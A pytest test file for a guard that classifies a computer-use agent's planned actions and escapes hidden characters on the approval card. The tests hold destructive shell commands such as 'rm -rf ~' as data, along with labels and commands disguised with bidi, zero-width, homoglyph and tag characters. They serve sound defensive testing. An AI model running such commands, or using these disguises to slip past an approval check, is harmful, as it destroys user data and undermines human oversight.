        "Del\u034fete",  # combining grapheme joiner
        "Del\u00adete",  # soft hyphen
        "\uff24\uff25\uff2c\uff25\uff34\uff25",  # full-width DELETE
        "D\u0435l\u0435t\u0435",  # Cyrillic e
        "\u0412uy now",  # Cyrillic B
    ):
        state = screen(el(9, "AXButton", label))
        verdict = verdict_for("click", {"element_id": 9}, state)
        assert verdict is not None, repr(label)
        assert verdict.category in (GuardCategory.DELETE, GuardCategory.PURCHASE), repr(label)
        # The card still shows the fillers escaped rather than hiding them.
        fillers = "\u3164\u115f\u1160\uffa0\u2800\u034f\u00ad"
        assert not any(ch in verdict.what for ch in fillers), repr(label)
    # Credential labels and settings names use the same skeleton.
    field = screen(el(9, "AXTextField", "Pass\u3164word"))
    assert category_of("type_text", {"element_id": 9, "text": "x"}, field) is (
        GuardCategory.CREDENTIAL
    )
    assert category_of("open_app", {"name": "Syst\u0435m S\u0435ttings"}, screen()) is (
        GuardCategory.SETTINGS
    )


_INVISIBLE = ("Cc", "Cf", "Zl", "Zp")


def test_shell_command_with_newline_and_bidi_is_shown_escaped() -> None:
    command = "ls\nrm -rf ~ \u202e\u200btxt.exe\t\x1b[2J\u2066x\u2069\ufeff\r"
    # Validation now refuses ESC/CR in commands (Ruling 68); the card's escaping is still
    # checked on a hand-built action as defence in depth.
    verdict = Guard().check(
        PlannedAction(name="run_shell", args={"command": command}, intent="x"), screen()
    )
    assert verdict is not None
    for what in (verdict.what, verdict.full_what):
        assert not any(unicodedata.category(ch) in _INVISIBLE for ch in what), what
        for escaped in ("\\n", "\\u202e", "\\u200b", "\\t", "\\x1b", "\\u2066",
                        "\\u2069", "\\ufeff", "\\r"):
            assert escaped in what, escaped
    assert verdict.what == "Run shell command: " + (
        "ls\\nrm -rf ~ \\u202e\\u200btxt.exe\\t\\x1b[2J\\u2066x\\u2069\\ufeff\\r"
    )
    # Labels, app names and hosts shown on the card are escaped the same way.
    spoof = screen(el(9, "AXButton", "Send\u202e\u200d"), app="Mail\nApproved",
                   bundle="com.apple.mail")
    clicked = verdict_for("click", {"element_id": 9}, spoof)
    assert clicked is not None
    assert not any(unicodedata.category(ch) in _INVISIBLE for ch in clicked.what)
    assert clicked.what == 'Click "Send\\u202e\\u200d" in Mail\\nApproved'
    # Invisible characters cannot dodge the word rules either.
    # Ruling 48: an app name with an invisible character never reaches the guard.
    from agent_host.computer_use.actions import InvalidAction

    with pytest.raises(InvalidAction):
        verdict_for("open_app", {"name": "System Settings\u200b"}, screen())
    hidden = screen(el(9, "AXButton", "De\u200blete"))
    assert category_of("click", {"element_id": 9}, hidden) is GuardCategory.DELETE


def test_long_command_truncation_is_marked() -> None:
    command = "echo " + "a" * 3000 + " && rm -rf ~"
    verdict = verdict_for("run_shell", {"command": command}, screen())
    assert verdict is not None
    shown = verdict.what.removeprefix("Run shell command: ")
    hidden = len(command) - len(shown.split("… (+")[0])
    assert verdict.what.endswith(f"… (+{hidden} more chars)")
    assert len(verdict.what) < 600
    assert verdict.full_what == f"Run shell command: {command}"
    assert command in verdict.full_what  # the whole command stays available to the card
    # Short commands are shown whole, without a marker.
    short = verdict_for("run_shell", {"command": "ls -la"}, screen())
    assert short is not None and short.what == short.full_what == "Run shell command: ls -la"
    # Characters outside the BMP (e.g. Unicode tag characters) are escaped in full.
    # (Validation refuses them in commands, Ruling 77; the escaping is defence in depth.)
    tagged = Guard().check(
        PlannedAction(name="run_shell", args={"command": "ls\U000e0041"}, intent="x"), screen()
    )
    assert tagged is not None and tagged.what == "Run shell command: ls\\U000e0041"
    # A verdict built without full_what falls back to what.
    built = GuardVerdict(GuardCategory.SHELL, "Run x", "why", "k", False)
    assert built.full_what == "Run x"


def test_canvas_typing_into_focused_document_not_credential() -> None:
    # R25: a focused document surface (web canvas, generic group) is a known receiver.
    docs = screen(el(1, "AXWebArea", "Untitled document - Google Docs",
                     (0.0, 88.0, 1440.0, 812.0), focused=True),
                  url="https://docs.google.com/document/d/1", app="Google Chrome",
                  bundle="com.google.Chrome")
    assert category_of("type_text", {"text": "Hello"}, docs) is None
    # R25': a model-chosen non-field element id is never a known receiver.
    assert category_of("type_text", {"element_id": 1, "text": "Hello"}, docs) is (
        GuardCategory.CREDENTIAL
    )
    # R25': a focused group is a document only in the canvas tier.
    group = screen(el(1, "AXGroup", "Canvas", (0.0, 88.0, 1440.0, 812.0), focused=True))
    assert category_of("type_text", {"text": "Hello"}, group) is GuardCategory.CREDENTIAL
    canvas = screen(el(1, "AXGroup", "Board", (0.0, 88.0, 1440.0, 812.0), focused=True),
                    tier="canvas")
    assert category_of("type_text", {"text": "Hello"}, canvas) is None
    assert category_of("type_text", {"x": 600, "y": 400, "text": "Hi", **WHY}, canvas) is None
    # Still CREDENTIAL: a secret-looking focused receiver, or no focused element at all.
    secret = screen(el(1, "AXGroup", "Password", (0.0, 88.0, 1440.0, 812.0), focused=True))
    assert category_of("type_text", {"text": "x"}, secret) is GuardCategory.CREDENTIAL
    nothing = screen(el(1, "AXWebArea", "Page", (0.0, 88.0, 1440.0, 812.0)))
    verdict = verdict_for("type_text", {"text": "x"}, nothing)
    assert verdict is not None and verdict.category is GuardCategory.CREDENTIAL


def test_selecting_file_row_named_delete_not_guarded() -> None:
    # R26': rows, cells, outline rows, list items and static text are content when they
    # sit inside a table, outline or list.
    finder = screen(
        el(8, "AXOutline", "Files", (90.0, 90.0, 700.0, 200.0)),
        el(1, "AXRow", "Delete me.txt", (100.0, 100.0, 600.0, 20.0), subrole="AXOutlineRow"),
        el(2, "AXCell", "Delete me.txt", (100.0, 100.0, 300.0, 20.0)),
        el(3, "AXStaticText", "Delete me.txt", (110.0, 102.0, 200.0, 16.0)),
        el(4, "AXRow", "Your order has shipped", (100.0, 130.0, 600.0, 20.0)),
        el(5, "AXOutlineRow", "Trash", (100.0, 160.0, 600.0, 20.0)),
        el(6, "AXListItem", "Remove duplicates (draft)", (100.0, 190.0, 600.0, 20.0)),
        el(7, "AXStaticText", "Buy milk", (100.0, 220.0, 100.0, 20.0)),
        app="Finder",
        bundle="com.apple.finder",
    )
    for element_id in range(1, 8):
        assert category_of("click", {"element_id": element_id}, finder) is None, element_id
        assert category_of("double_click", {"element_id": element_id}, finder) is None
    # R26': a heading outside any list keeps the delete words (fail closed).
    headline = screen(el(1, "AXHeading", "How to delete your old accounts"),
                      url="https://news.example/")
    assert category_of("click", {"element_id": 1}, headline) is GuardCategory.DELETE


def test_delete_button_still_guarded() -> None:
    state = screen(
        el(1, "AXButton", "Delete", (100.0, 100.0, 80.0, 24.0)),
        el(2, "AXStaticText", "Delete", (110.0, 104.0, 60.0, 16.0)),
        el(3, "AXLink", "Delete account", (100.0, 200.0, 120.0, 20.0)),
        el(4, "AXMenuItem", "Move to Trash", (100.0, 300.0, 150.0, 20.0)),
        el(5, "AXButton", "", (300.0, 100.0, 30.0, 30.0)),
        el(6, "AXImage", "Delete", (305.0, 105.0, 20.0, 20.0)),
        el(7, "AXMenuBarItem", "Delete", (500.0, 0.0, 60.0, 24.0)),
        el(8, "AXPopUpButton", "Remove", (100.0, 400.0, 100.0, 24.0)),
    )
    for element_id in range(1, 9):
        assert category_of("click", {"element_id": element_id}, state) is (
            GuardCategory.DELETE
        ), element_id
    toolbar = screen(el(1, "AXButton", "Delete", subrole="AXToolbarButton"))
    assert category_of("click", {"element_id": 1}, toolbar) is GuardCategory.DELETE


def test_unresolved_coordinate_click_uses_intent_words() -> None:
    canvas = screen(tier="canvas")
    cases = {
        "Click Delete": GuardCategory.DELETE,
        "Press the Buy now button": GuardCategory.PURCHASE,
        "Click Send to post the reply": GuardCategory.SEND_SUBMIT,
        "Click Allow": GuardCategory.PERMISSION,
        "Click Don't Save": GuardCategory.DISCARD_UNSAVED,
    }
    for intent, expected in cases.items():
        args = {"intent": intent, "x": 600, "y": 400, **WHY}
        verdict = Guard().check(validate_action("click", args, canvas), canvas)
        assert verdict is not None and verdict.category is expected, intent
    plain = {"intent": "Click the blue square", "x": 600, "y": 400, **WHY}
    assert Guard().check(validate_action("click", plain, canvas), canvas).category is GuardCategory.UNKNOWN
    # Keys with nothing focused and drags with an unresolved source use the intent too.
    key = validate_action("key", {"intent": "Delete the selected file", "combo": "cmd+d"},
                          canvas)
    key_verdict = Guard().check(key, canvas)
    assert key_verdict is not None and key_verdict.category is GuardCategory.DELETE
    # A resolved target is classified by the target, not by the intent.
    resolved = screen(el(1, "AXButton", "Blue", (500.0, 300.0, 200.0, 200.0)))
    args = {"intent": "Click Delete", "x": 600, "y": 400, **WHY}
    assert Guard().check(validate_action("click", args, resolved), resolved) is None


def test_drop_outside_front_window_is_delete() -> None:
    state = screen(
        el(1, "AXWindow", "Documents", (100.0, 100.0, 800.0, 600.0), focused=True),
        el(2, "AXCell", "Report.pdf", (150.0, 150.0, 60.0, 60.0)),
        el(3, "AXCell", "Projects", (300.0, 150.0, 60.0, 60.0)),
        el(4, "AXImage", "Projects on desktop", (1300.0, 840.0, 60.0, 50.0)),
        app="Finder",
        bundle="com.apple.finder",
    )
    outside = verdict_for("drag", {"element_id": 2, "to_x": 1320, "to_y": 860, **WHY}, state)
    assert outside is not None and outside.category is GuardCategory.DELETE
    assert not outside.allow_for_task_permitted
    by_id = verdict_for("drag", {"element_id": 2, "to_element_id": 4}, state)
    assert by_id is not None and by_id.category is GuardCategory.DELETE
    # Inside the front window, onto a folder: not guarded.
    assert category_of("drag", {"element_id": 2, "to_element_id": 3}, state) is None
    assert category_of("drag", {"element_id": 2, "to_x": 320, "to_y": 170, **WHY}, state) is None
    # A destination id that no longer resolves fails closed as well.
    stale = PlannedAction(name="drag", args={"element_id": 2, "to_element_id": 999}, intent="x")
    stale_verdict = Guard().check(stale, state)
    assert stale_verdict is not None and stale_verdict.category is GuardCategory.DELETE


def test_new_task_clears_allowances_keeps_denials() -> None:
    state = screen(
        el(90, "AXWindow", "Window", (0.0, 0.0, 1440.0, 900.0)), 
        el(1, "AXButton", "Send", (100.0, 100.0, 60.0, 24.0)),
        el(2, "AXButton", "Next", (200.0, 100.0, 60.0, 24.0)),
        app="Mail",
        bundle="com.apple.mail",
    )
    guard = Guard()
    send = guard.check(plan("click", {"element_id": 1}, state), state)
    nxt = guard.check(plan("click", {"element_id": 2}, state), state)
    assert send is not None and nxt is not None
    guard.record(send, "task")
    guard.record(nxt, "deny")
    assert guard.is_preallowed(send) and guard.is_denied(nxt)
    guard.new_task()
    assert not guard.is_preallowed(send)
    assert guard.is_denied(nxt)


def test_literal_backslash_n_is_distinguishable() -> None:
    literal = verdict_for("run_shell", {"command": "printf 'a\\nb'"}, screen())
    newline = verdict_for("run_shell", {"command": "printf 'a\nb'"}, screen())
    assert literal is not None and newline is not None
    assert literal.what != newline.what
    assert literal.what == "Run shell command: printf 'a\\\\nb'"
    assert newline.what == "Run shell command: printf 'a\\nb'"
    labelled = verdict_for("click", {"element_id": 9},
                           screen(el(9, "AXButton", "Send \\u202e")))
    assert labelled is not None and labelled.what == 'Click "Send \\\\u202e" in Safari'


# --- scope rules ----------------------------------------------------------------------


def test_allow_for_task_covers_same_target_only() -> None:
    state = screen(
        el(90, "AXWindow", "Window", (0.0, 0.0, 1440.0, 900.0)), 
        el(1, "AXSearchField", "Search", (400.0, 100.0, 300.0, 30.0), focused=True),
        el(2, "AXButton", "Send", (800.0, 100.0, 60.0, 30.0)),
        el(3, "AXButton", "Save", (900.0, 100.0, 60.0, 30.0)),
        app="Mail",
        bundle="com.apple.mail",
    )
    guard = Guard()
    enter = guard.check(plan("key", {"combo": "return"}, state), state)
    assert enter is not None and enter.category is GuardCategory.SEND_SUBMIT
    assert not guard.is_preallowed(enter)
    guard.record(enter, "task")

    # The same search box again (even re-perceived with a new id and frame) is covered.
    again_state = screen(
        el(90, "AXWindow", "Window", (0.0, 0.0, 1440.0, 900.0)), 
        el(7, "AXSearchField", "SEARCH", (410.0, 120.0, 300.0, 30.0), focused=True),
        app="Mail",
        bundle="com.apple.mail",
    )
    again = guard.check(plan("key", {"combo": "return"}, again_state), again_state)
    assert again is not None and guard.is_preallowed(again)

    # A different target, the same target in another app, or another category is not.
    send = guard.check(plan("click", {"element_id": 2}, state), state)
    save = guard.check(plan("click", {"element_id": 3}, state), state)
    assert send is not None and not guard.is_preallowed(send)
    assert save is not None and not guard.is_preallowed(save)
    other_app = screen(el(90, "AXWindow", "Window", (0.0, 0.0, 1440.0, 900.0)), el(1, "AXSearchField", "Search", focused=True), app="Notes",
                       bundle="com.apple.Notes")
    elsewhere = guard.check(plan("key", {"combo": "return"}, other_app), other_app)
    assert elsewhere is not None and not guard.is_preallowed(elsewhere)

    # Web forms are scoped by host.
    web_a = screen(el(90, "AXWindow", "Window", (0.0, 0.0, 1440.0, 900.0)), el(1, "AXTextField", "Search", focused=True), url="https://a.example/x")
    web_a2 = screen(el(90, "AXWindow", "Window", (0.0, 0.0, 1440.0, 900.0)), el(4, "AXTextField", "Search", focused=True), url="https://a.example/y?q=1")
    web_b = screen(el(90, "AXWindow", "Window", (0.0, 0.0, 1440.0, 900.0)), el(1, "AXTextField", "Search", focused=True), url="https://b.example/x")
    first = guard.check(plan("key", {"combo": "return"}, web_a), web_a)
    assert first is not None
    guard.record(first, "task")
    same_host = guard.check(plan("key", {"combo": "return"}, web_a2), web_a2)
    other_host = guard.check(plan("key", {"combo": "return"}, web_b), web_b)
    assert same_host is not None and guard.is_preallowed(same_host)
    assert other_host is not None and not guard.is_preallowed(other_host)

    # "Allow for this task" is refused where it is not offered, and "once" never sticks.
    trash = screen(el(5, "AXButton", "Delete"))
    delete = guard.check(plan("click", {"element_id": 5}, trash), trash)
    assert delete is not None and not delete.allow_for_task_permitted
    with pytest.raises(ValueError):
        guard.record(delete, "task")
    guard.record(delete, "once")
    assert not guard.is_preallowed(delete)
    with pytest.raises(ValueError):
        guard.record(delete, "maybe")  # type: ignore[arg-type]


def test_denied_target_stays_denied() -> None:
    state = fixture_state("screen_state_chrome_truncated.json")
    guard = Guard()
    verdict = guard.check(plan("click", {"element_id": 6}, state), state)
    assert verdict is not None
    assert not guard.is_denied(verdict)
    guard.record(verdict, "deny")
    assert guard.is_denied(verdict)

    # Re-proposed after a re-perceive (new id, moved frame), or as a key press with the
    # button focused: same category + same target, still denied.
    moved = screen(
        el(11, "AXButton", "next", (850.0, 540.0, 80.0, 40.0)),
        url="https://accounts.example.com/other-page",
        app="Google Chrome",
        bundle="com.google.Chrome",
    )
    again = guard.check(plan("double_click", {"element_id": 11}, moved), moved)
    assert again is not None and guard.is_denied(again)

    # A timeout counts as a denial.
    shell = guard.check(plan("run_shell", {"command": "rm -rf ~/tmp/x"}, state), state)
    assert shell is not None
    guard.record(shell, "timeout")
    assert guard.is_denied(shell)
    other = guard.check(plan("run_shell", {"command": "ls"}, state), state)
    assert other is not None and not guard.is_denied(other)

    # I7: a denial is final for the session. "Allow for this task" can't lift it (the
    # session never re-asks a denied target), and a denial withdraws a task allowance.
    with pytest.raises(ValueError):
        guard.record(verdict, "task")
    assert guard.is_denied(verdict) and not guard.is_preallowed(verdict)
    later = Guard()
    later.record(verdict, "task")
    assert later.is_preallowed(verdict)
    later.record(verdict, "deny")
    assert later.is_denied(verdict) and not later.is_preallowed(verdict)


# --- ring rule ------------------------------------------------------------------------


def test_guard_module_imports_only_stdlib_and_cu_modules() -> None:
    tree = ast.parse(Path(guard_module.__file__).read_text(encoding="utf-8"))
    imported: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            imported.update(alias.name for alias in node.names)
        elif isinstance(node, ast.ImportFrom) and node.module:
            imported.add(node.module)
    local = {name for name in imported if name.startswith("agent_host")}
    assert local <= {
        "agent_host.computer_use.actions",
        "agent_host.computer_use.screen_state",
    }
    roots = {name.split(".")[0] for name in imported - local}
    assert roots <= set(sys.stdlib_module_names), roots - set(sys.stdlib_module_names)


# --- fix round 1: Critical ------------------------------------------------------------

WEB_LOGIN = "https://bank.example/login"


def _login_form(*, bundle: str = "com.google.Chrome", url: str = WEB_LOGIN) -> ScreenState:
    return screen(
        el(1, "AXWindow", "Bank", (0.0, 0.0, 1440.0, 900.0), focused=True),
        el(3, "AXTextField", "Email", (100.0, 100.0, 200.0, 20.0), focused=True),
        el(
            4, "AXTextField", "Password", (100.0, 130.0, 200.0, 20.0),
            subrole="AXSecureTextField", secure=True,
        ),
        app="Chrome", bundle=bundle, url=url,
    )


def _typed_category(args: dict[str, Any], state: ScreenState) -> GuardCategory | None:
    """The guard's category for a hand-built type_text (validation bypassed)."""
    action = PlannedAction(name="type_text", args={"mode": "insert", **args}, intent="x")
    verdict = Guard().check(action, state)
    return verdict.category if verdict else None


def _category(name: str, args: dict[str, Any], state: ScreenState) -> GuardCategory | None:
    verdict = Guard().check(plan(name, args, state), state)
    return verdict.category if verdict else None


@pytest.mark.parametrize("url", [WEB_LOGIN, ""])
def test_tab_in_typed_text_moving_into_password_field_is_credential(url: str) -> None:
    state = _login_form(url=url, bundle="com.google.Chrome" if url else "com.apple.Safari")
    args = {"element_id": 3, "text": "user@x.com\tS3cret", "mode": "insert"}
    verdict = Guard().check(plan("type_text", args, state), state)
    assert verdict is not None and verdict.category is GuardCategory.CREDENTIAL
    assert "S3cret" not in verdict.what + verdict.full_what + verdict.why + verdict.target_key


def test_tab_then_trailing_newline_is_credential_not_only_submit() -> None:
    state = _login_form()
    args = {"element_id": 3, "text": "user@x.com\tS3cret\n", "mode": "insert"}
    assert _category("type_text", args, state) is GuardCategory.CREDENTIAL


@pytest.mark.parametrize("ch", ["\t", "\x1b", "\x0b", "\x0c", "\x00", "\x7f", "\x85", "\u2028"])
def test_control_characters_in_typed_text_outside_terminal_are_credential(ch: str) -> None:
    # No secure element anywhere: a control character still moves focus or acts as a key.
    state = screen(
        el(3, "AXTextField", "Name", (100.0, 100.0, 200.0, 20.0), focused=True),
        el(5, "AXTextField", "Notes", (100.0, 140.0, 200.0, 20.0)),
    )
    args = {"element_id": 3, "text": f"Sam{ch}more", "mode": "insert"}
    # Hand-built: Ruling 92 makes validation refuse all but tab first (defense in depth).
    assert _typed_category(args, state) is GuardCategory.CREDENTIAL


def test_newline_mid_text_with_secure_field_present_is_credential() -> None:
    state = _login_form()
    args = {"element_id": 3, "text": "user@x.com\nS3cret", "mode": "insert"}
    assert _category("type_text", args, state) is GuardCategory.CREDENTIAL


def test_single_trailing_newline_without_other_controls_stays_submit() -> None:
    state = _login_form()
    for text in ("user@x.com\n", "user@x.com\r", "user@x.com\r\n"):
        args = {"element_id": 3, "text": text, "mode": "insert"}
        assert _category("type_text", args, state) is GuardCategory.SEND_SUBMIT, text


def test_multiline_text_in_native_text_area_without_secure_field_is_not_guarded() -> None:
    state = screen(
        el(3, "AXTextArea", "Body", (100.0, 100.0, 600.0, 400.0), focused=True),
        app="TextEdit", bundle="com.apple.TextEdit",
    )
    args = {"element_id": 3, "text": "line one\nline two\n", "mode": "insert"}
    assert _category("type_text", args, state) is None


def _focused_secure(label: str = "Password", *, secure: bool = True) -> ScreenState:
    return screen(
        el(1, "AXWindow", "Login", (0.0, 0.0, 1440.0, 900.0)),
        el(
            8, "AXTextField", label, (100.0, 100.0, 200.0, 20.0),
            subrole="AXSecureTextField" if secure else "", focused=True, secure=secure,
        ),
    )


@pytest.mark.parametrize("combo", ["a", "1", "cmd+v", "shift+a", "return", "space", "delete"])
def test_key_presses_into_focused_secure_field_are_credential(combo: str) -> None:
    state = _focused_secure()
    verdict = Guard().check(plan("key", {"combo": combo}, state), state)
    assert verdict is not None and verdict.category is GuardCategory.CREDENTIAL
    assert not verdict.allow_for_task_permitted


@pytest.mark.parametrize("label", ["Card number", "CVV", "Verification code"])
def test_key_presses_into_credential_labelled_field_are_credential(label: str) -> None:
    state = _focused_secure(label, secure=False)
    for combo in ("4", "cmd+v", "return"):
        verdict = Guard().check(plan("key", {"combo": combo}, state), state)
        assert verdict is not None and verdict.category is GuardCategory.CREDENTIAL, combo


@pytest.mark.parametrize("combo", ["tab", "shift+tab", "left", "escape", "up"])
def test_navigation_keys_in_secure_field_are_not_credential(combo: str) -> None:
    state = _focused_secure()
    assert _category("key", {"combo": combo}, state) is None


# --- fix round 1: Important + rulings ---------------------------------------------------

WIN = (0.0, 0.0, 1440.0, 900.0)
SHEET = (400.0, 200.0, 600.0, 300.0)


def _window(label: str = "Doc", *, focused: bool = False) -> Element:
    return el(1, "AXWindow", label, WIN, focused=focused)


def _verdict(name: str, args: dict[str, Any], state: ScreenState, intent: str = "") -> Any:
    action = validate_action(name, {"intent": intent or f"test {name}", **args}, state)
    return Guard().check(action, state)


def _cat(name: str, args: dict[str, Any], state: ScreenState, intent: str = "") -> Any:
    verdict = _verdict(name, args, state, intent)
    return verdict.category if verdict else None


def _trash_sheet(*, focus_cancel: bool) -> ScreenState:
    return screen(
        _window("Finder", focused=not focus_cancel),
        el(2, "AXSheet", "", SHEET),
        el(
            3, "AXStaticText",
            "Are you sure you want to permanently erase the items in the Trash? "
            "You can't undo this action.",
            (420.0, 220.0, 500.0, 40.0),
        ),
        el(4, "AXButton", "Empty Trash", (800.0, 450.0, 120.0, 30.0)),
        el(5, "AXButton", "Cancel", (650.0, 450.0, 120.0, 30.0), focused=focus_cancel),
        app="Finder", bundle="com.apple.finder",
    )


@pytest.mark.parametrize("focus_cancel", [True, False])
@pytest.mark.parametrize("combo", ["return", "enter", "keypad_enter"])
def test_return_in_destructive_sheet_takes_default_button_category(
    focus_cancel: bool, combo: str
) -> None:
    assert _cat("key", {"combo": combo}, _trash_sheet(focus_cancel=focus_cancel)) is (
        GuardCategory.DELETE
    )


def _save_sheet(dialog_role: str = "AXSheet", subrole: str = "") -> ScreenState:
    return screen(
        _window("Untitled", focused=True),
        el(2, dialog_role, "", SHEET, subrole=subrole),
        el(
            3, "AXStaticText", "Do you want to save the changes made to the document?",
            (420.0, 220.0, 500.0, 40.0),
        ),
        el(6, "AXButton", "Don't Save", (500.0, 450.0, 120.0, 30.0)),
        el(7, "AXButton", "Cancel", (650.0, 450.0, 120.0, 30.0)),
        el(8, "AXButton", "Save", (800.0, 450.0, 120.0, 30.0)),
        app="TextEdit", bundle="com.apple.TextEdit",
    )


@pytest.mark.parametrize(
    "role, subrole", [("AXSheet", ""), ("AXWindow", "AXDialog"), ("AXDialog", ""),
                      ("AXWindow", "AXSystemDialog")]
)
def test_cmd_d_in_save_dialog_is_discard_unsaved(role: str, subrole: str) -> None:
    state = _save_sheet(role, subrole)
    assert _cat("key", {"combo": "cmd+d"}, state) is GuardCategory.DISCARD_UNSAVED
    # G1: "Don't Save" is not a back-out phrase, and the map does not mark the default
    # button, so Return may press it: DISCARD_UNSAVED (fail closed).
    assert _cat("key", {"combo": "return"}, state) is GuardCategory.DISCARD_UNSAVED


@pytest.mark.parametrize("combo", ["cmd+c", "cmd+a", "cmd+v", "cmd+x", "cmd+z"])
def test_clipboard_combos_in_a_dialog_are_not_guarded(combo: str) -> None:
    assert _cat("key", {"combo": combo}, _save_sheet()) is None


@pytest.mark.parametrize(
    "focused, bundle, url",
    [
        (el(3, "AXRow", "Re: invoice", (0.0, 0.0, 400.0, 20.0), focused=True),
         "com.apple.mail", ""),
        (el(3, "AXImage", "IMG_0001", (0.0, 0.0, 100.0, 100.0), focused=True),
         "com.apple.Photos", ""),
        (el(3, "AXWebArea", "Inbox", (0.0, 0.0, 1400.0, 800.0), focused=True),
         "com.google.Chrome", "https://mail.google.com/"),
        (el(3, "AXList", "Files", (0.0, 0.0, 400.0, 400.0), focused=True),
         "com.apple.finder", ""),
        (el(3, "AXCell", "a.txt", (0.0, 0.0, 400.0, 20.0), focused=True),
         "com.apple.finder", ""),
        (None, "com.apple.finder", ""),
    ],
)
@pytest.mark.parametrize("combo", ["delete", "backspace", "forward_delete"])
def test_plain_delete_key_with_non_text_focus_is_delete(
    focused: Element | None, bundle: str, url: str, combo: str
) -> None:
    elements = [_window()] + ([focused] if focused else [])
    state = screen(*elements, bundle=bundle, url=url)
    assert _cat("key", {"combo": combo}, state) is GuardCategory.DELETE


def test_plain_delete_key_in_text_field_is_not_guarded() -> None:
    state = screen(_window(), el(3, "AXTextField", "Name", focused=True))
    assert _cat("key", {"combo": "delete"}, state) is None


@pytest.mark.parametrize(
    "combo, bundle, url",
    [
        ("cmd+shift+d", "com.apple.mail", ""),
        ("cmd+return", "com.google.Chrome", "https://x.example/"),
        ("ctrl+return", "com.google.Chrome", "https://x.example/"),
        ("cmd+return", "com.apple.mail", ""),
    ],
)
def test_send_shortcuts_are_submit(combo: str, bundle: str, url: str) -> None:
    state = screen(
        _window(), el(9, "AXTextArea", "Message body", (100.0, 100.0, 600.0, 400.0), focused=True),
        bundle=bundle, url=url,
    )
    assert _cat("key", {"combo": combo}, state) is GuardCategory.SEND_SUBMIT


@pytest.mark.parametrize("combo", ["#", "shift+3"])
def test_hash_key_in_web_mail_is_delete(combo: str) -> None:
    for focused in (
        el(3, "AXWebArea", "Inbox", (0.0, 0.0, 1400.0, 800.0), focused=True),
        el(4, "AXRow", "Re: hi", (0.0, 100.0, 1400.0, 20.0), focused=True),
    ):
        state = screen(_window(), focused, bundle="com.google.Chrome",
                       url="https://mail.google.com/mail/u/0/")
        assert _cat("key", {"combo": combo}, state) is GuardCategory.DELETE


TERMINAL_LIKE = [
    "com.apple.ScriptEditor2", "com.apple.Automator", "co.zeit.hyper", "org.tabby",
    "com.raphaelamorim.rio", "dev.commandline.waveterm", "dev.zed.Zed",
]


@pytest.mark.parametrize("bundle", TERMINAL_LIKE)
def test_script_and_terminal_apps_fail_closed_to_shell(bundle: str) -> None:
    state = screen(
        _window(), el(9, "AXTextArea", "", (100.0, 100.0, 600.0, 400.0), focused=True),
        bundle=bundle, app=bundle,
    )
    assert _cat("type_text", {"text": "rm -rf ~\n", "mode": "insert"}, state) is (
        GuardCategory.SHELL
    )
    assert _cat("key", {"combo": "cmd+r"}, state) is GuardCategory.SHELL


@pytest.mark.parametrize("bundle", ["com.apple.ScriptEditor2", "com.apple.Automator"])
@pytest.mark.parametrize("label", ["Run", "Run the Script", "Compile"])
def test_run_button_in_script_apps_is_shell(bundle: str, label: str) -> None:
    state = screen(_window(), el(5, "AXButton", label), bundle=bundle)
    expected = GuardCategory.SHELL if label.startswith("Run") else None
    assert _cat("click", {"element_id": 5}, state) is expected


@pytest.mark.parametrize("bundle", ["com.jetbrains.intellij", "com.jetbrains.pycharm"])
def test_jetbrains_integrated_terminal_is_shell(bundle: str) -> None:
    terminal = screen(
        _window(), el(9, "AXTextArea", "Terminal: Local", (0.0, 600.0, 1400.0, 300.0),
                      focused=True), bundle=bundle,
    )
    assert _cat("type_text", {"text": "rm -rf ~\n", "mode": "insert"}, terminal) is (
        GuardCategory.SHELL
    )
    editor = screen(
        _window(), el(9, "AXTextArea", "Editor", (0.0, 0.0, 1400.0, 600.0), focused=True),
        bundle=bundle,
    )
    assert _cat("type_text", {"text": "x = 1", "mode": "insert"}, editor) is None
    assert _cat("key", {"combo": "cmd+s"}, screen(_window(), bundle=bundle)) is GuardCategory.SHELL


EXECUTABLE_EXTENSIONS = [
    "command", "sh", "tool", "app", "pkg", "mpkg", "terminal", "workflow", "scpt", "applescript",
]


@pytest.mark.parametrize("ext", EXECUTABLE_EXTENSIONS)
@pytest.mark.parametrize("role", ["AXRow", "AXCell", "AXImage", "AXStaticText", "AXTextField"])
def test_double_clicking_an_executable_is_shell(ext: str, role: str) -> None:
    state = screen(
        _window(), el(2, "AXOutline", "Files", (0.0, 0.0, 800.0, 800.0)),
        el(3, role, f"Setup.{ext.upper() if ext == 'sh' else ext}", (100.0, 100.0, 200.0, 20.0)),
        app="Finder", bundle="com.apple.finder",
    )
    assert _cat("double_click", {"element_id": 3}, state) is GuardCategory.SHELL


@pytest.mark.parametrize("combo", ["cmd+o", "cmd+down"])
def test_opening_selected_executable_by_keyboard_is_shell(combo: str) -> None:
    outline = Element(
        id=2, role="AXOutline", subrole="", label="Files", value="",
        frame=(0.0, 0.0, 800.0, 800.0), enabled=True, focused=True, selected=False,
        secure=False, text_selection=None, actions=(),
    )
    row = Element(
        id=3, role="AXRow", subrole="", label="install.pkg", value="",
        frame=(0.0, 100.0, 800.0, 20.0), enabled=True, focused=False, selected=True,
        secure=False, text_selection=None, actions=(),
    )
    state = screen(_window(), outline, row, app="Finder", bundle="com.apple.finder")
    assert _cat("key", {"combo": combo}, state) is GuardCategory.SHELL
    focused_row = screen(
        _window(), el(3, "AXRow", "run.command", focused=True), bundle="com.apple.finder"
    )
    assert _cat("key", {"combo": combo}, focused_row) is GuardCategory.SHELL


def test_double_clicking_a_document_is_not_shell() -> None:
    state = screen(
        _window(), el(2, "AXOutline", "Files", (0.0, 0.0, 800.0, 800.0)),
        el(3, "AXRow", "notes.txt", (100.0, 100.0, 200.0, 20.0)), bundle="com.apple.finder",
    )
    assert _cat("double_click", {"element_id": 3}, state) is None


@pytest.mark.parametrize(
    "target, tier",
    [
        (el(2, "AXWebArea", "Account settings", (0.0, 80.0, 1440.0, 820.0)), "ax"),
        (el(2, "AXScrollArea", "", (0.0, 80.0, 1440.0, 820.0)), "ax"),
        (el(2, "AXGroup", "", (0.0, 80.0, 1440.0, 820.0)), "ax"),
        (el(2, "AXButton", "", (680.0, 480.0, 40.0, 40.0)), "ax"),
        (None, "canvas"),  # only the window is under the point
    ],
)
def test_intent_words_apply_when_target_says_nothing(target: Element | None, tier: str) -> None:
    elements = [_window("Account")] + ([target] if target else [])
    state = screen(*elements, bundle="com.google.Chrome", url="https://x.example/s", tier=tier)
    args = {"x": 700.0, "y": 500.0, "why_coordinates": "no element"}
    assert _cat("click", args, state, intent="Click Delete account to delete it") is (
        GuardCategory.DELETE
    )
    by_id = {"element_id": target.id} if target else args
